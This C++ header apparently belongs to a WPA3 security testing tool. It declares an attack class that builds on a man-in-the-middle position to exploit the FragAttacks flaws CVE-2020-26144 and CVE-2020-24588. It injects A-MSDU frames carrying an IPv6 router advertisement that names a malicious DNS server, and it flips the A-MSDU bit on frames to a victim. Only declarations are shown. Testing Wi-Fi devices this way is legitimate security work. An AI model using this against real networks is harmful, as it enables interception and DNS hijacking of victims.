#pragma once
#include <chrono>
#include <vector>
#include "attacks/mc_mitm/mc_mitm.h"
#include "config/RunStatus.h"

namespace wpa3_tester::amsdu {
class AmsduAttack: public McMitm {
public:
	// inject_eapol_amsdu -> enable CVE-2020-26144 mode (fires once after GotMitm)
	bool inject_eapol_amsdu = false;
	// IPv6 address of malicious DNS server embedded in ICMPv6 RDNSS option
	// e.g. "::ffff:192.168.1.100" for attacker's IPv4 mapped to IPv6
	std::string attacker_dns_v6 = "::1";
	// CVE-2020-24588: destination IPv4 address (the client's ip_addr).
	// When set, trigger packets are sent after GotMitm and their inner frame size is computed automatically.
	std::string victim_ip;
	int trigger_count = 3;
	// Delay (ms) between GotMitm and the injection/trigger. Gives capture
	// observers (tshark) time to start so the flipped frame and the client's
	// reaction can be captured. 0 = fire immediately.
	int hook_delay_ms = 0;
	using McMitm::McMitm;
	void run(RunStatus &rs, int timeout_sec) override;
	void handle_rx_real_chan(const frame_raw_t &raw) override;
	void handle_rx_rogue_chan(const frame_raw_t &raw) override;
	// called by hooks after GotMitm
	void schedule_hooks();
	void inject_amsdu_26144();
	void send_trigger_24588();
	void send_dns_query();
private:
	void process_pending_hooks();
	void fire_hooks();
	bool hooks_pending_ = false;
	std::chrono::steady_clock::time_point hooks_deadline_{};
	bool dns_pending_ = false;
	bool dns_sent_ = false;
	std::chrono::steady_clock::time_point dns_deadline_{};
	bool cve24588_flipped_ = false;
	bool cve26144_injected_ = false;
	size_t trigger_inner_size_ = 0;
	[[nodiscard]] bool is_client_data_frame(const frame_raw_t &raw) const;
	// --- CVE-2020-24588 helpers ---
	[[nodiscard]] bool is_trigger_frame(const frame_raw_t &raw) const;
	static void flip_amsdu_bit(frame_raw_t &raw);
	[[nodiscard]] size_t compute_trigger_inner_size() const;
	// --- CVE-2020-26144 helpers ---
	// Build the IPv6 RA A-MSDU subframe (LLC/SNAP IPv6 + IPv6 + ICMPv6 RA + RDNSS).
	[[nodiscard]] std::vector<uint8_t> build_ra_subframe(const MacAddr &sa) const;
	// Build complete A-MSDU frame payload with malformed EAPOL prefix so it
	// still parses after Linux 4.9+/FreeBSD strips the first 8-byte RFC1042
	// header, followed by the IPv6 RA subframe (FragAttacks eapol-amsdu-bad).
	[[nodiscard]] std::vector<uint8_t> build_amsdu_payload() const;
};
}
